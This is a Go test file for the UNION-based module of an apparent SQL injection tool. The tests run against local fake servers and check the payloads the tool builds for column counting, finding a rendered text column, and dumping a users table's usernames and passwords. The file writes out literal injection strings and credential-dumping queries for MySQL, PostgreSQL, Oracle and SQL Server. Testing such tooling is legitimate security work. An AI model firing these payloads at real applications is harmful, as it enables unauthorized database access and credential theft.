package union

import (
	"context"
	"html"
	"net/http"
	"net/http/httptest"
	"regexp"
	"strconv"
	"strings"
	"testing"
	"time"

	"github.com/SobhanYasami/sqlex/internal/config"
	"github.com/SobhanYasami/sqlex/internal/inject"
	"github.com/SobhanYasami/sqlex/internal/request"
)

func TestNullListWidth(t *testing.T) {
	for n, want := range map[int]string{
		0: "",
		1: "NULL",
		3: "NULL,NULL,NULL",
	} {
		if got := nullList(n); got != want {
			t.Errorf("nullList(%d) = %q, want %q", n, got, want)
		}
	}
}

// A bare SELECT is a syntax error on Oracle, so the padding needs a dummy
// FROM. Emitting the same payload for every back end is how a three-column
// Oracle target reports "no column count found".
func TestOracleUnionPayloadHasFromDual(t *testing.T) {
	got := UnionPayload("' ", "-- wXyW", "Oracle", 2)
	if got != "' UNION SELECT NULL,NULL FROM DUAL-- wXyW" {
		t.Fatalf("Oracle: got %q", got)
	}
	got = UnionPayload("' ", "-- wXyW", "MySQL", 2)
	if got != "' UNION SELECT NULL,NULL-- wXyW" {
		t.Fatalf("MySQL: got %q", got)
	}
}

func TestOrderByPayload(t *testing.T) {
	if got := orderByPayload("' ", "-- wXyW", 4); got != "' ORDER BY 4-- wXyW" {
		t.Fatalf("got %q", got)
	}
}

// The payload lands straight after the parameter's value, so an empty prefix
// still has to separate the two: "1" + "UNION SELECT ..." is "1UNION".
func TestEmptyPrefixStillSeparatesFromTheValue(t *testing.T) {
	if got := UnionPayload("", "-- ", "MySQL", 2); got != " UNION SELECT NULL,NULL-- " {
		t.Fatalf("union: got %q", got)
	}
	if got := orderByPayload("", "-- ", 2); got != " ORDER BY 2-- " {
		t.Fatalf("order by: got %q", got)
	}
	// A prefix that already ends in a space is not padded twice.
	if got := UnionPayload("') ", "-- ", "MySQL", 1); got != "') UNION SELECT NULL-- " {
		t.Fatalf("paren break-out: got %q", got)
	}
}

func TestCommentTerminatorDetection(t *testing.T) {
	for suffix, want := range map[string]bool{
		"-- wXyW":           true,
		" -- ":              true,
		"#":                 true,
		"/*":                true,
		"":                  false,
		" OR '04586'='4586": false,
	} {
		if got := hasCommentTerminator(suffix); got != want {
			t.Errorf("hasCommentTerminator(%q) = %v, want %v", suffix, got, want)
		}
	}
}

// fakeTarget stands in for a `SELECT a,b,c FROM products WHERE category='X'`
// that lets the DBMS error reach the response body.
func fakeTarget(cols int) *httptest.Server {
	unionRE := regexp.MustCompile(`(?i)UNION\s+SELECT\s+([A-Z, ]+?)(?:\s+FROM\s+DUAL)?(?:--.*)?$`)
	orderRE := regexp.MustCompile(`(?i)ORDER\s+BY\s+(\d+)`)
	return httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		v := r.URL.Query().Get("category")
		fail := func() {
			w.WriteHeader(http.StatusInternalServerError)
			_, _ = w.Write([]byte("<h1>Internal Server Error</h1>" +
				"<p>You have an error in your SQL syntax; check the manual " +
				"that corresponds to your MySQL server version</p>"))
		}
		switch {
		case unionRE.MatchString(v):
			m := unionRE.FindStringSubmatch(v)
			if len(strings.Split(m[1], ",")) != cols {
				fail()
				return
			}
			_, _ = w.Write([]byte("<html><body>rows: gift, gift, gift, (null)</body></html>"))
		case orderRE.MatchString(v):
			n, _ := strconv.Atoi(orderRE.FindStringSubmatch(v)[1])
			if n > cols {
				fail()
				return
			}
			_, _ = w.Write([]byte("<html><body>rows: gift, gift, gift</body></html>"))
		default:
			_, _ = w.Write([]byte("<html><body>rows: gift, gift, gift</body></html>"))
		}
	}))
}

func detectAgainst(t *testing.T, srv *httptest.Server, backend string) *Result {
	t.Helper()
	cfg := config.DefaultConfig()
	cfg.URL = srv.URL + "/filter?category=Gifts"
	cfg.Timeout = 10 * time.Second
	rs := config.NewRunState()
	client, err := request.NewClient("", true, cfg.Timeout)
	if err != nil {
		t.Fatalf("client: %v", err)
	}
	res, err := Detect(context.Background(), cfg, rs, client, Ctx{
		Inject: inject.InjectCtx{
			URL:           cfg.URL,
			Parameter:     request.Parameter{Key: "category", Value: "Gifts"},
			InjectionType: "GET",
			Backend:       backend,
		},
		Base:    &request.HTTPResponse{StatusCode: 200},
		Prefix:  "' ",
		Suffix:  "-- wXyW",
		Backend: backend,
		MaxCols: 8,
	})
	if err != nil {
		t.Fatalf("Detect: %v", err)
	}
	return res
}

func TestDetectFindsColumnCount(t *testing.T) {
	srv := fakeTarget(3)
	defer srv.Close()

	res := detectAgainst(t, srv, "MySQL")
	if res.Count != 3 {
		t.Fatalf("Count = %d, want 3", res.Count)
	}
	if !res.Agree() {
		t.Errorf("ramps disagreed: union=%d orderby=%d", res.UnionCount, res.OrderByCount)
	}
	if res.NullList != "NULL,NULL,NULL" {
		t.Errorf("NullList = %q", res.NullList)
	}
	if !strings.Contains(res.Payload, "UNION SELECT NULL,NULL,NULL") {
		t.Errorf("Payload = %q", res.Payload)
	}
}

// The ramp must stop at the first width that parses. Continuing past it on a
// back end that pads short SELECTs would report the ceiling instead.
func TestDetectStopsAtFirstAcceptedWidth(t *testing.T) {
	srv := fakeTarget(2)
	defer srv.Close()

	res := detectAgainst(t, srv, "MySQL")
	if res.UnionCount != 2 {
		t.Fatalf("UnionCount = %d, want 2", res.UnionCount)
	}
	for _, p := range res.Probes {
		if strings.Contains(p.Payload, "UNION") && p.N > 2 {
			t.Errorf("probed width %d after concluding at 2", p.N)
		}
	}
}

// Nothing here is a SELECT the UNION can attach to; the probe has to say so
// rather than return the ceiling.
func TestDetectReportsNothingOnNonSelect(t *testing.T) {
	srv := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		w.WriteHeader(http.StatusInternalServerError)
		_, _ = w.Write([]byte("You have an error in your SQL syntax near MySQL"))
	}))
	defer srv.Close()

	res := detectAgainst(t, srv, "MySQL")
	if res.Count != 0 {
		t.Fatalf("Count = %d, want 0", res.Count)
	}
}

func TestTextPayloadPlacesLiteralAtPosition(t *testing.T) {
	got := TextPayload("' ", "-- wXyW", "PostgreSQL", "yZPgAd", 2, 3)
	if got != "' UNION SELECT NULL,'yZPgAd',NULL-- wXyW" {
		t.Fatalf("got %q", got)
	}
	// Oracle still needs the dummy FROM.
	got = TextPayload("' ", "-- ", "Oracle", "abc", 1, 2)
	if got != "' UNION SELECT 'abc',NULL FROM DUAL-- " {
		t.Fatalf("oracle: got %q", got)
	}
}

// A caller-supplied --union-value is not guaranteed to be alphanumeric, and an
// unescaped quote in it would break out of the literal and corrupt every probe.
func TestTextPayloadEscapesEmbeddedQuote(t *testing.T) {
	got := TextPayload("' ", "-- ", "MySQL", "a'b", 1, 1)
	if got != "' UNION SELECT 'a''b'-- " {
		t.Fatalf("got %q", got)
	}
}

// A digit-leading token can be read as a number by a lenient back end, which
// would make a numeric column look string-compatible.
func TestRandomProbeValueIsLettersOnly(t *testing.T) {
	for i := 0; i < 50; i++ {
		v := randomProbeValue()
		if v == "" {
			t.Fatal("empty probe value")
		}
		for _, r := range v {
			if (r < 'a' || r > 'z') && (r < 'A' || r > 'Z') {
				t.Fatalf("non-letter %q in probe value %q", r, v)
			}
		}
	}
}

// textTarget stands in for `SELECT num, txt, num FROM ...`: the middle column
// takes a string and is rendered, the outer two are numeric and error.
// Column 3 is a variant -- it accepts the string but the template drops it.
func textTarget(stringCols map[int]bool, renderedCols map[int]bool) *httptest.Server {
	re := regexp.MustCompile(`(?i)UNION\s+SELECT\s+(.+?)(?:\s+FROM\s+DUAL)?(?:--.*)?$`)
	return httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		v := r.URL.Query().Get("category")
		m := re.FindStringSubmatch(v)
		if m == nil {
			_, _ = w.Write([]byte("<html><body>rows: gift</body></html>"))
			return
		}
		var shown []string
		for i, col := range strings.Split(m[1], ",") {
			col = strings.TrimSpace(col)
			if col == "NULL" {
				continue
			}
			if !stringCols[i+1] {
				w.WriteHeader(http.StatusInternalServerError)
				_, _ = w.Write([]byte("You have an error in your SQL syntax; check the manual " +
					"that corresponds to your MySQL server version"))
				return
			}
			if renderedCols[i+1] {
				shown = append(shown, strings.Trim(col, "'"))
			}
		}
		_, _ = w.Write([]byte("<html><body>rows: gift " + strings.Join(shown, " ") + "</body></html>"))
	}))
}

func TestDetectTextColumnFindsTheRenderedStringColumn(t *testing.T) {
	srv := textTarget(map[int]bool{2: true, 3: true}, map[int]bool{2: true})
	defer srv.Close()

	cfg := config.DefaultConfig()
	cfg.URL = srv.URL + "/filter?category=Gifts"
	rs := config.NewRunState()
	client, err := request.NewClient("", true, cfg.Timeout)
	if err != nil {
		t.Fatal(err)
	}
	res, err := DetectTextColumn(context.Background(), cfg, rs, client, Ctx{
		Inject: inject.InjectCtx{
			URL:           cfg.URL,
			Parameter:     request.Parameter{Key: "category", Value: "Gifts"},
			InjectionType: "GET",
			Backend:       "MySQL",
		},
		Base:    &request.HTTPResponse{StatusCode: 200},
		Prefix:  "' ",
		Suffix:  "-- ",
		Backend: "MySQL",
	}, 3, "yZPgAd")
	if err != nil {
		t.Fatalf("DetectTextColumn: %v", err)
	}
	if len(res.Columns) != 1 || res.Columns[0] != 2 {
		t.Errorf("Columns = %v, want [2]", res.Columns)
	}
	// Column 3 takes the string but is never printed: usable for neither the
	// lab's purpose nor an operator's, and it must not be reported as if it were.
	if len(res.ParsedOnly) != 1 || res.ParsedOnly[0] != 3 {
		t.Errorf("ParsedOnly = %v, want [3]", res.ParsedOnly)
	}
	if !strings.Contains(res.Payload, "NULL,'yZPgAd',NULL") {
		t.Errorf("Payload = %q", res.Payload)
	}
}

// Nothing renders: the caller has to hear "no", not the first column that parsed.
func TestDetectTextColumnReportsNothingWhenNoColumnRenders(t *testing.T) {
	srv := textTarget(map[int]bool{1: true, 2: true, 3: true}, map[int]bool{})
	defer srv.Close()

	cfg := config.DefaultConfig()
	cfg.URL = srv.URL + "/filter?category=Gifts"
	client, _ := request.NewClient("", true, cfg.Timeout)
	res, err := DetectTextColumn(context.Background(), cfg, config.NewRunState(), client, Ctx{
		Inject: inject.InjectCtx{
			URL:           cfg.URL,
			Parameter:     request.Parameter{Key: "category", Value: "Gifts"},
			InjectionType: "GET",
		},
		Base:   &request.HTTPResponse{StatusCode: 200},
		Prefix: "' ", Suffix: "-- ", Backend: "MySQL",
	}, 3, "yZPgAd")
	if err != nil {
		t.Fatal(err)
	}
	if len(res.Columns) != 0 {
		t.Errorf("Columns = %v, want none", res.Columns)
	}
	if len(res.ParsedOnly) != 3 {
		t.Errorf("ParsedOnly = %v, want all three", res.ParsedOnly)
	}
	if res.Payload != "" {
		t.Errorf("Payload = %q, want empty", res.Payload)
	}
}

func TestDetectTextColumnNeedsAColumnCount(t *testing.T) {
	cfg := config.DefaultConfig()
	client, _ := request.NewClient("", true, cfg.Timeout)
	if _, err := DetectTextColumn(context.Background(), cfg, config.NewRunState(), client,
		Ctx{}, 0, "x"); err == nil {
		t.Fatal("expected an error when the column count is unknown")
	}
}

func TestConcatExprIsBackendNative(t *testing.T) {
	for _, tc := range []struct{ backend, want string }{
		{"PostgreSQL", "COALESCE(CAST(username AS TEXT),'')||'~'||COALESCE(CAST(password AS TEXT),'')"},
		{"MySQL", "CONCAT(IFNULL(CAST(username AS CHAR),''),'~',IFNULL(CAST(password AS CHAR),''))"},
		{"Oracle", "NVL(CAST(username AS VARCHAR2(4000)),'')||'~'||NVL(CAST(password AS VARCHAR2(4000)),'')"},
		{"Microsoft SQL Server", "ISNULL(CAST(username AS NVARCHAR(4000)),'')+'~'+ISNULL(CAST(password AS NVARCHAR(4000)),'')"},
	} {
		if got := concatExpr(tc.backend, []string{"username", "password"}, "~"); got != tc.want {
			t.Errorf("%s:\n got  %s\n want %s", tc.backend, got, tc.want)
		}
	}
}

// Without the coalesce a single NULL field annihilates the whole concatenation
// on every back end bar MySQL's CONCAT_WS, so one empty password silently drops
// that user's row instead of showing an empty field.
func TestConcatExprCoalescesEveryColumn(t *testing.T) {
	got := concatExpr("PostgreSQL", []string{"a", "b", "c"}, "|")
	if strings.Count(got, "COALESCE") != 3 {
		t.Fatalf("not every column coalesced: %s", got)
	}
	if strings.Count(got, "CAST(") != 3 {
		t.Fatalf("not every column cast to text: %s", got)
	}
}

func TestDumpPayloadFencesTheRowAndNamesTheTable(t *testing.T) {
	got := DumpPayload("' ", "-- ", "PostgreSQL", "users",
		[]string{"username", "password"}, 2, 2, "MARK", "SEP")
	want := "' UNION SELECT NULL,'MARK'||COALESCE(CAST(username AS TEXT),'')||'SEP'||" +
		"COALESCE(CAST(password AS TEXT),'')||'MARK' FROM users-- "
	if got != want {
		t.Fatalf("\n got  %s\n want %s", got, want)
	}
}

// dumpTarget renders the fenced value the way an application renders any other
// row: HTML-escaped, inside markup, alongside the reflected payload.
func dumpTarget(rows [][2]string) *httptest.Server {
	re := regexp.MustCompile(`(?is)UNION SELECT NULL,'([A-Za-z]+)'\|\|.*?\|\|'([A-Za-z]+)'\|\|.*?\|\|'([A-Za-z]+)' FROM users`)
	return httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		v := r.URL.Query().Get("category")
		m := re.FindStringSubmatch(v)
		if m == nil {
			_, _ = w.Write([]byte("<html><body><p>" + html.EscapeString(v) + "</p>rows: gift</body></html>"))
			return
		}
		marker, sep := m[1], m[2]
		var b strings.Builder
		// The echo of the request comes first, exactly as the real target does.
		b.WriteString("<html><body><p>" + html.EscapeString(v) + "</p>")
		for _, row := range rows {
			b.WriteString("<th>" + html.EscapeString(marker+row[0]+sep+row[1]+marker) + "</th>")
		}
		b.WriteString("</body></html>")
		_, _ = w.Write([]byte(b.String()))
	}))
}

func TestDumpTableReadsFencedRows(t *testing.T) {
	srv := dumpTarget([][2]string{
		{"administrator", "s3cr3t"},
		{"wiener", "peter"},
		{"o'brien", "quote'd"},
	})
	defer srv.Close()

	cfg := config.DefaultConfig()
	cfg.URL = srv.URL + "/filter?category=Pets"
	client, _ := request.NewClient("", true, cfg.Timeout)
	res, err := DumpTable(context.Background(), cfg, config.NewRunState(), client, Ctx{
		Inject: inject.InjectCtx{
			URL:           cfg.URL,
			Parameter:     request.Parameter{Key: "category", Value: "Pets"},
			InjectionType: "GET",
		},
		Base:   &request.HTTPResponse{StatusCode: 200},
		Prefix: "' ", Suffix: "-- ", Backend: "PostgreSQL",
	}, "users", []string{"username", "password"}, 2, 2)
	if err != nil {
		t.Fatalf("DumpTable: %v", err)
	}
	if len(res.Rows) != 3 {
		t.Fatalf("got %d rows, want 3: %v", len(res.Rows), res.Rows)
	}
	if res.Rows[0][0] != "administrator" || res.Rows[0][1] != "s3cr3t" {
		t.Errorf("row 0 = %v", res.Rows[0])
	}
	// HTML entities have to be decoded, or an apostrophe comes back as &#39;.
	if res.Rows[2][0] != "o'brien" || res.Rows[2][1] != "quote'd" {
		t.Errorf("row 2 = %v, want [o'brien quote'd]", res.Rows[2])
	}
	if res.Truncated != 0 {
		t.Errorf("Truncated = %d", res.Truncated)
	}
}

func TestDumpTableRequiresColumnsAndAValidPosition(t *testing.T) {
	cfg := config.DefaultConfig()
	client, _ := request.NewClient("", true, cfg.Timeout)
	if _, err := DumpTable(context.Background(), cfg, config.NewRunState(), client,
		Ctx{}, "users", nil, 1, 2); err == nil {
		t.Error("expected an error with no columns named")
	}
	if _, err := DumpTable(context.Background(), cfg, config.NewRunState(), client,
		Ctx{}, "users", []string{"username"}, 3, 2); err == nil {
		t.Error("expected an error for a position outside the column count")
	}
}
